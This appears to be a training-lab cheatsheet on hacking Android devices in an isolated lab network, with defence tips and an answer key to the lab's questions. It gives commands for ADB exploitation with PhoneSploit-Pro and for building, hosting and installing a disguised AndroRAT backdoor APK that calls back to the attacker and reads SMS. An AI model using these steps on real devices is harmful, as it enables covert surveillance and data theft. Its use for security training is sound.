# HACKING MOBILE PLATFORMS - ULTIMATE MIND MAP CHEATSHEET

---

## 🌳 THE BIG PICTURE

```
HACKING MOBILE PLATFORMS
│
├── WHAT? → Exploiting vulnerabilities in smartphones and tablets
├── WHY?  → Mobile devices store passwords, emails, banking info
├── HOW?  → ADB exploitation, malicious APKs, RATs
│
├── WHY MOBILE DEVICES ARE TARGETS:
│   ├── Store critical data (contacts, passwords, calendars)
│   ├── Used for banking and payments
│   ├── Always connected to Internet
│   ├── Users often skip security updates
│   ├── BYOD policies in organizations
│   ├── Lax security compared to desktops
│   └── People think mobile browsing is safe
│
├── MOBILE ATTACK VECTORS:
│   ├── Malicious APK files
│   ├── Phishing via SMS (SMiShing)
│   ├── Exploiting ADB (Android Debug Bridge)
│   ├── Man-in-the-Middle attacks
│   ├── Malware and spyware
│   ├── WiFi-based attacks
│   └── Bluetooth attacks
│
├── WHAT ATTACKERS CAN DO:
│   ├── Read SMS messages
│   ├── Access contacts and call logs
│   ├── Track GPS location
│   ├── Record audio/video
│   ├── Take screenshots
│   ├── Install/uninstall apps
│   ├── Open links remotely
│   └── Full device control
│
└── ANDROID ARCHITECTURE:
    ├── System Apps
    ├── Java API Framework
    ├── Native C/C++ Libraries
    ├── Android Runtime
    ├── Hardware Abstraction Layer (HAL)
    └── Linux Kernel
```

---

## 🖥️ LAB ENVIRONMENT MAP

```
NETWORK: 10.10.1.0/24
│
├── 🟥 Parrot Security (10.10.1.13)
│   ├── Login: attacker / toor
│   ├── Role: ATTACKER in all labs
│   ├── Tools: PhoneSploit-Pro, AndroRAT
│   └── Used in: Lab 1 Task 1, Lab 1 Task 2
│
├── 📱 Android Emulator (10.10.1.14)
│   ├── Role: VICTIM device
│   ├── ADB port: 5555
│   ├── Tools: Chrome, AVG AntiVirus
│   └── Used in: All labs
│
└── KEY PORTS:
    ├── 5555 → ADB (Android Debug Bridge)
    ├── 4444 → AndroRAT listener
    └── 80 → Apache web server (payload delivery)
```

---

## 📘 LAB 1: HACK ANDROID DEVICES

### 🔴 TASK 1: EXPLOIT ANDROID VIA ADB USING PhoneSploit-Pro

#### WHAT IS ADB
```
ADB (Android Debug Bridge):
│
├── WHAT? → Command-line tool to communicate with Android devices
├── PURPOSE → Install apps, debug, access shell
├── PORT → TCP 5555 (wireless connection)
│
├── NORMAL USE (Developers):
│   ├── Debug apps during development
│   ├── Install test applications
│   ├── Access device logs
│   └── Run shell commands
│
├── MALICIOUS USE (Attackers):
│   ├── Connect to device remotely
│   ├── Install malware
│   ├── Steal data
│   ├── Control device
│   └── Take screenshots
│
└── VULNERABILITY:
    ├── ADB sometimes left enabled on port 5555
    ├── No authentication by default
    ├── Anyone who connects can control the device
    └── Attackers use Shodan to find ADB-enabled devices
```

#### WHAT IS PhoneSploit-Pro
```
PhoneSploit-Pro:
│
├── WHAT? → Tool to exploit Android devices via ADB
├── WRITTEN IN → Python
├── PURPOSE → Automate ADB exploitation
│
├── FEATURES:
│   ├── Connect to device
│   ├── Take screenshots
│   ├── List installed apps
│   ├── Run/stop apps remotely
│   ├── Access device shell
│   ├── Download files
│   ├── Open links on device
│   ├── Get device info
│   ├── Screen record
│   ├── Lock/unlock device
│   └── Install/uninstall apps
│
└── SIMPLE ANALOGY:
    ├── ADB = unlocked back door to Android
    ├── PhoneSploit = toolkit for that back door
    └── If door is open, you can do ANYTHING inside
```

#### HOW - Step by Step
```
Machine: Parrot Security (10.10.1.13)
Target: Android Device (10.10.1.14)
│
├── STEP 1: Launch PhoneSploit-Pro
│   ├── sudo su (password: toor)
│   ├── cd PhoneSploit-Pro
│   └── python3 phonesploitpro.py
│       └── When asked "Do you still want to continue?" → Y
│
├── STEP 2: Connect to Target Device
│   ├── Type: 1 (Connect a Device)
│   ├── Enter IP: 10.10.1.14
│   └── Result: Connected through port 5555
│       (If timeout, try again - type 1 again)
│
├── STEP 3: Take Screenshot
│   ├── Type: 6 (Get Screenshot)
│   ├── Enter location: /home/attacker/Desktop
│   ├── Press Enter
│   └── When asked "Open the file?" → Y
│       → See screenshot of victim's device screen
│
├── STEP 4: List Installed Apps
│   ├── Type: 13 (List Installed Apps)
│   ├── Type: 2 (List all packages)
│   └── Result: ALL installed apps displayed
│       ├── com.android.calculator2 (Calculator)
│       ├── com.android.camera2 (Camera)
│       ├── com.android.chrome (Chrome)
│       └── ... many more
│
├── STEP 5: Run an App Remotely
│   ├── Type: 10 (Run an app)
│   ├── Type: 2 (Enter Package Name Manually)
│   ├── Type: com.android.calculator2
│   └── RESULT: Calculator opens on victim's device!
│       (Switch to Android to verify)
│
├── STEP 6: Access Device Shell
│   ├── Type: 14 (Access Device Shell)
│   ├── Shell prompt appears
│   │
│   ├── Commands inside shell:
│   │   ├── pwd → shows root directory (/)
│   │   ├── ls → lists all files
│   │   ├── cd sdcard → go to SD card
│   │   ├── ls → see all folders
│   │   ├── cd Download → go to Downloads
│   │   ├── ls → see downloaded files
│   │   └── exit → return to main menu
│   │
│   └── NOTE: Can browse entire file system!
│
├── STEP 7: Open Link on Device
│   ├── Type: N (Next page of options)
│   ├── Type: 23 (Open a Link on Device)
│   ├── Enter URL: https://pranx.com/hacker/
│   └── RESULT: Link opens on victim's device!
│       (Switch to Android to verify)
│
└── STEP 8: Get Device Information
    ├── Type: 27 (Get Device Information)
    └── RESULT: Complete device info displayed
        ├── Device model
        ├── Android version
        ├── Serial number
        └── Other hardware details
```

#### PhoneSploit-Pro MENU OPTIONS
```
MAIN MENU:
│
├──  1. Connect a Device
├──  2. Disconnect all Devices
├──  3. List Connected Devices
├──  4. Enter Device Shell
├──  5. Screen Record
├──  6. Get Screenshot
├──  7. Screen Mirror
├──  8. Pull Folders/Files from Device
├──  9. Push Folders/Files to Device
├── 10. Run an App
├── 11. Stop an App
├── 12. Clear App Data
├── 13. List Installed Apps
├── 14. Access Device Shell
│
├── (Press N for Next Page)
│
├── 23. Open a Link on Device
├── 27. Get Device Information
└── ... more options
```

#### ATTACK FLOW VISUAL
```
ATTACKER (Parrot)              ANDROID DEVICE (10.10.1.14)
10.10.1.13                     Port 5555 (ADB)
│                                │
├── PhoneSploit-Pro              │
│   Option 1: Connect ──────────→│ CONNECTED!
│                                │
├── Option 6: Screenshot ───────→│
│   ◄── Screenshot file ────────┤ (sees victim's screen)
│                                │
├── Option 13: List apps ───────→│
│   ◄── All app packages ───────┤ (knows what's installed)
│                                │
├── Option 10: Run app ─────────→│
│                                ├── Calculator opens!
│                                │
├── Option 14: Shell access ────→│
│                                ├── Full file system access
│   ├── pwd, ls, cd              │
│   └── Browse all files         │
│                                │
├── Option 23: Open link ───────→│
│                                ├── Website opens in browser
│                                │
├── Option 27: Device info ─────→│
│   ◄── Model, version, etc. ───┤
│                                │
└── FULL CONTROL OF DEVICE!      │
```

---

### 🔴 TASK 2: HACK ANDROID USING AndroRAT

#### WHAT IS AndroRAT
```
AndroRAT (Android Remote Access Tool):
│
├── WHAT? → Tool to create malicious APK and control Android
├── WRITTEN IN → Java (client) + Python (server)
├── PURPOSE → Full remote control of Android device
│
├── WHAT IT DOES:
│   ├── Creates a malicious APK file
│   ├── APK looks like a legitimate app (e.g., "SecurityUpdate")
│   ├── Victim installs the APK
│   ├── APK runs silently in background
│   ├── Persists across reboots (auto-starts)
│   ├── Connects back to attacker's machine
│   └── Attacker gets full control
│
├── WHAT ATTACKER CAN ACCESS:
│   ├── Device information
│   ├── SMS messages (inbox)
│   ├── MAC address
│   ├── GPS location
│   ├── SIM card details
│   ├── IP address
│   ├── Contacts
│   └── Much more
│
└── SIMPLE ANALOGY:
    ├── Create a Trojan horse (fake app)
    ├── Victim installs it thinking it's safe
    ├── Horse opens the gates (backdoor)
    └── Attacker walks right in
```

#### WHAT IS AN APK
```
APK (Android Package Kit):
│
├── WHAT? → Installation file for Android apps
├── LIKE → .exe for Windows, .dmg for Mac
├── CONTAINS → Code, resources, manifest, certificates
│
├── LEGITIMATE APK:
│   └── Downloaded from Google Play Store
│
└── MALICIOUS APK:
    ├── Created by attacker
    ├── Contains backdoor/RAT
    ├── Disguised as legitimate app
    └── Hosted on attacker's web server
```

#### HOW - Step by Step
```
Machine: Parrot Security (10.10.1.13)
Target: Android Device (10.10.1.14)
│
├── PHASE 1: CREATE MALICIOUS APK
│   │
│   ├── STEP 1: Navigate to AndroRAT
│   │   ├── sudo su (password: toor)
│   │   └── cd AndroRAT
│   │
│   ├── STEP 2: Build the APK
│   │   └── python3 androRAT.py --build -i 10.10.1.13
│   │       -p 4444 -o SecurityUpdate.apk
│   │   │
│   │   ├── --build → create new APK
│   │   ├── -i 10.10.1.13 → attacker's IP (callback)
│   │   ├── -p 4444 → callback port
│   │   └── -o SecurityUpdate.apk → output filename
│   │
│   └── RESULT: SecurityUpdate.apk created at
│       /home/attacker/AndroRAT/
│
│
├── PHASE 2: HOST THE APK
│   │
│   ├── STEP 3: Copy to web server
│   │   └── cp /home/attacker/AndroRAT/SecurityUpdate.apk
│   │       /var/www/html/share/
│   │
│   ├── (If share folder doesn't exist):
│   │   ├── mkdir /var/www/html/share
│   │   ├── chmod -R 755 /var/www/html/share
│   │   └── chown -R www-data:www-data /var/www/html/share
│   │
│   ├── STEP 4: Start web server
│   │   └── service apache2 start
│   │
│   └── APK now available at:
│       http://10.10.1.13/share/SecurityUpdate.apk
│
│
├── PHASE 3: START LISTENER
│   │
│   ├── STEP 5: Start AndroRAT listener
│   │   └── python3 androRAT.py --shell -i 0.0.0.0 -p 4444
│   │   │
│   │   ├── --shell → start listener mode
│   │   ├── -i 0.0.0.0 → listen on all interfaces
│   │   └── -p 4444 → listen on port 4444
│   │
│   └── AndroRAT is now waiting for connections...
│
│
├── PHASE 4: VICTIM INSTALLS APK (Android Device)
│   │
│   ├── STEP 6: Open Chrome browser
│   │   └── Go to: http://10.10.1.13/share
│   │
│   ├── STEP 7: Download the APK
│   │   ├── Click: SecurityUpdate.apk
│   │   ├── Allow permissions if asked
│   │   └── Click: Keep (if security warning)
│   │
│   ├── STEP 8: Install the APK
│   │   ├── Click: Open (after download)
│   │   ├── Click: INSTALL
│   │   ├── If "blocked by Play Protect" → INSTALL ANYWAY
│   │   ├── If "Send for scanning?" → DON'T SEND
│   │   └── Click: OPEN
│   │
│   └── Malicious app now running in background!
│       Victim doesn't know anything is wrong.
│
│
└── PHASE 5: CONTROL THE DEVICE (Parrot Security)
    │
    ├── STEP 9: Session opens automatically
    │   └── "Interpreter session opened" with 10.10.1.14
    │
    ├── STEP 10: Explore available commands
    │   └── Type: help
    │       ├── deviceInfo → device details
    │       ├── getSMS inbox → read text messages
    │       ├── getMACAddress → get MAC address
    │       ├── getLocation → GPS coordinates
    │       ├── getContacts → contact list
    │       ├── getCallLogs → call history
    │       └── ... and more
    │
    ├── STEP 11: Get device information
    │   └── Type: deviceInfo
    │
    ├── STEP 12: Read SMS messages
    │   └── Type: getSMS inbox
    │       └── File saved at /home/attacker/AndroRAT/Dumps
    │
    ├── STEP 13: Get MAC address
    │   └── Type: getMACAddress
    │
    └── STEP 14: Exit
        └── Type: exit
```

#### AndroRAT COMMANDS REFERENCE
```bash
# === BUILD APK ===
python3 androRAT.py --build -i [attacker_IP] -p [port] -o [filename.apk]

# === START LISTENER ===
python3 androRAT.py --shell -i 0.0.0.0 -p [port]

# === INSIDE INTERPRETER SESSION ===
help              # Show all commands
deviceInfo        # Device details
getSMS inbox      # Read SMS messages
getMACAddress     # Get MAC address
getLocation       # GPS coordinates
getContacts       # Contact list
getCallLogs       # Call history
exit              # Close session
```

#### AndroRAT FLAGS EXPLAINED
```
FLAG          │ MEANING
──────────────┼──────────────────────────
--build       │ Build/create APK file
--shell       │ Start listener (interpreter)
-i            │ IP address (attacker's for build, 0.0.0.0 for listen)
-p            │ Port number (4444)
-o            │ Output APK filename
```

#### AndroRAT ATTACK FLOW
```
ATTACKER (Parrot)              ANDROID DEVICE
10.10.1.13                     10.10.1.14
│                                │
├── Create SecurityUpdate.apk    │
├── Host on Apache server        │
├── Start listener (port 4444)   │
│                                │
│                                ├── Opens Chrome
│                                ├── Goes to 10.10.1.13/share
│                                ├── Downloads APK
│                                ├── Installs APK
│                                ├── Opens app
│                                │
│   ◄── Connection received ─────┤ (APK calls back to attacker)
│                                │
├── deviceInfo ─────────────────→│ → device details
├── getSMS inbox ───────────────→│ → all text messages
├── getMACAddress ──────────────→│ → MAC address
├── getLocation ────────────────→│ → GPS location
│                                │
└── FULL CONTROL!                │
    App survives reboots!        │
    Victim doesn't know!         │
```

---

## 📘 LAB 2: SECURE ANDROID DEVICES

### 🔴 TASK 1: SECURE USING AVG ANTIVIRUS

#### WHAT IS AVG ANTIVIRUS
```
AVG AntiVirus:
│
├── WHAT? → Mobile security tool for Android
├── PURPOSE → Protect against viruses, malware, threats
│
├── FEATURES:
│   ├── Malware scanning and removal
│   ├── App Lock
│   ├── Photo Vault
│   ├── Wi-Fi Security Scan
│   ├── Hack Alerts
│   ├── App Permissions advisor
│   └── Real-time protection
│
└── WHY USE IT:
    ├── Detects malicious APKs (like our SecurityUpdate.apk!)
    ├── Removes malware automatically
    ├── Scans installed apps for threats
    └── Ongoing protection
```

#### HOW - Step by Step
```
Device: Android Emulator (10.10.1.14)
│
├── STEP 1: Reboot device
│   ├── Commands icon → Power and Display
│   └── Reset/Reboot machine → Yes
│
├── STEP 2: Launch AVG AntiVirus
│   ├── Swipe up home screen
│   └── Click AVG AntiVirus app
│
├── STEP 3: Initial Setup
│   ├── Click GET STARTED
│   ├── Click SKIP (top-right)
│   └── Click "Continue with Ads" (or consent)
│
├── STEP 4: Start Security Scan
│   ├── Click START SCAN
│   ├── Click OK for permissions
│   ├── Allow access to photos/media/files
│   └── Wait for scan to complete
│
├── STEP 5: Review Threats Found
│   │
│   ├── THREATS SCREEN appears
│   │   ├── Shows all malware found
│   │   ├── Example: Backdoor.apk detected
│   │   ├── Example: SecurityUpdate.apk detected
│   │   └── Shows file locations
│   │
│   └── Click RESOLVE to fix issues
│
├── STEP 6: Remove Malware
│   ├── Click REMOVE for each detected malware
│   ├── Example: /storage/emulated/0/Download/Backdoor.apk
│   ├── Click OK if uninstall pop-up appears
│   └── Repeat for all detected threats
│
├── STEP 7: Handle Remaining Alerts
│   ├── Click ellipsis (...) on remaining alerts
│   └── Select Ignore to dismiss
│
└── STEP 8: Scan Complete
    ├── "Scan finished" window appears
    ├── Click "X" to close
    └── Device is now CLEAN!
```

#### AVG SCAN FLOW
```
BEFORE SCAN:                    AFTER SCAN:
│                                │
├── Backdoor.apk (MALWARE)      ├── Backdoor.apk → REMOVED ✅
├── SecurityUpdate.apk (RAT)    ├── SecurityUpdate.apk → REMOVED ✅
├── Other suspicious files      ├── Other threats → REMOVED ✅
│                                │
└── Device COMPROMISED!          └── Device CLEAN!
```

---

## 📋 ALL COMMANDS IN ONE PLACE

### PhoneSploit-Pro
```bash
# Launch tool
sudo su                          # become root
cd PhoneSploit-Pro               # navigate to tool
python3 phonesploitpro.py        # run tool
# When asked → Y

# Inside PhoneSploit-Pro:
1   → Connect device (enter IP: 10.10.1.14)
6   → Take screenshot
10  → Run an app (enter package name)
13  → List installed apps (2 for all)
14  → Access device shell
N   → Next page of options
23  → Open link on device
27  → Get device information
```

### AndroRAT
```bash
# Create malicious APK
cd AndroRAT
python3 androRAT.py --build -i 10.10.1.13 -p 4444 -o SecurityUpdate.apk

# Setup file hosting
cp /home/attacker/AndroRAT/SecurityUpdate.apk /var/www/html/share/
service apache2 start

# Start listener
python3 androRAT.py --shell -i 0.0.0.0 -p 4444

# Inside interpreter session:
help              # show commands
deviceInfo        # device info
getSMS inbox      # read SMS
getMACAddress     # get MAC
exit              # close session
```

### File Sharing Setup (if needed)
```bash
mkdir /var/www/html/share
chmod -R 755 /var/www/html/share
chown -R www-data:www-data /var/www/html/share
service apache2 start
```

---

## ❓ ANSWERS TO ALL QUESTIONS

```
Q 17.1.1.1 → Package name of Camera app on Android?
ANSWER: com.android.camera2

Q 17.1.2.1 → Option to specify local IP in androRAT?
ANSWER: -i

Q 17.1.2.2 → Command to get SMS from inbox using androRAT?
ANSWER: getSMS inbox

Q 17.2.1.1 → Which screen shows malware list after scan?
ANSWER: Threats
```

---

## 🧩 HOW ALL LABS CONNECT

```
COMPLETE MOBILE HACKING UNDERSTANDING:
│
├── LAB 1 TASK 1: ADB EXPLOITATION (PhoneSploit-Pro)
│   ├── Exploit open ADB port (5555)
│   ├── No malware needed - just network access
│   ├── Screenshots, file access, app control
│   ├── Open links, get device info
│   └── LESSON: Open debug ports = full device compromise
│
├── LAB 1 TASK 2: MALICIOUS APK (AndroRAT)
│   ├── Create custom backdoor APK
│   ├── Host on web server
│   ├── Trick victim into installing
│   ├── Get persistent remote access
│   ├── Read SMS, get location, device info
│   └── LESSON: One malicious app = total control
│
└── LAB 2: DEFENSE (AVG AntiVirus)
    ├── Scan device for malware
    ├── Detect malicious APKs
    ├── Remove threats automatically
    └── LESSON: Security tools can detect and remove threats

ATTACK PATH:
Find Target → Exploit (ADB/APK) → Control Device → Steal Data

DEFENSE PATH:
Install AV → Scan → Detect Threats → Remove → Monitor
```

---

## 🛡️ DEFENSE CHEATSHEET

```
HOW TO PROTECT MOBILE DEVICES:
│
├── AGAINST ADB EXPLOITATION:
│   ├── Disable USB debugging when not needed
│   ├── Never leave ADB over WiFi enabled
│   ├── Use VPN on public networks
│   ├── Enable device authentication for ADB
│   └── Don't expose port 5555 to network
│
├── AGAINST MALICIOUS APKs:
│   ├── Only install from Google Play Store
│   ├── Enable Google Play Protect
│   ├── Don't allow "Unknown Sources" installation
│   ├── Read app permissions before installing
│   ├── Check app reviews and developer info
│   └── Use mobile antivirus (AVG, etc.)
│
├── GENERAL MOBILE SECURITY:
│   ├── Keep OS and apps updated
│   ├── Use strong screen lock (PIN, fingerprint)
│   ├── Enable device encryption
│   ├── Use secure WiFi connections
│   ├── Don't root/jailbreak device
│   ├── Regular security scans
│   ├── Enable remote wipe capability
│   └── Backup data regularly
│
└── FOR ORGANIZATIONS (BYOD):
    ├── Mobile Device Management (MDM)
    ├── App whitelisting
    ├── Network segmentation
    ├── Regular security audits
    └── Employee security training
```

---

## 🔑 REMEMBER THESE FOREVER

```
1.  ADB port 5555 = open door to Android device
2.  PhoneSploit-Pro = automates ADB exploitation
3.  AndroRAT = creates malicious APK + controls device
4.  APK = Android installation file (like .exe for Windows)
5.  --build creates APK, --shell starts listener
6.  -i = IP address, -p = port, -o = output file
7.  getSMS inbox = reads victim's text messages
8.  com.android.camera2 = Camera app package name
9.  AVG Threats screen = shows detected malware
10. Malicious APK survives reboots (persistent backdoor)
11. Victim must INSTALL the APK for AndroRAT to work
12. ADB exploitation needs NO installation on victim device
13. Port 4444 = common callback port for RATs
14. Always disable USB debugging on real devices
15. Google Play Protect helps but isn't foolproof
```

---

## 📊 COMPARISON: TWO ATTACK METHODS

```
FEATURE           │ PhoneSploit (ADB)      │ AndroRAT (APK)
──────────────────┼────────────────────────┼──────────────────
Requires install  │ NO                     │ YES (victim must install)
Port used         │ 5555 (ADB)             │ 4444 (custom)
Persistence       │ Only while connected   │ Survives reboots
Victim interaction│ NONE needed            │ Must download & install
Stealth           │ Less stealthy          │ Very stealthy
Access level      │ Shell + apps           │ Full device control
SMS access        │ Through shell          │ Direct (getSMS)
Difficulty        │ Easy (if ADB open)     │ Medium (social engineering)
Detection         │ Network monitoring     │ Antivirus (AVG)
```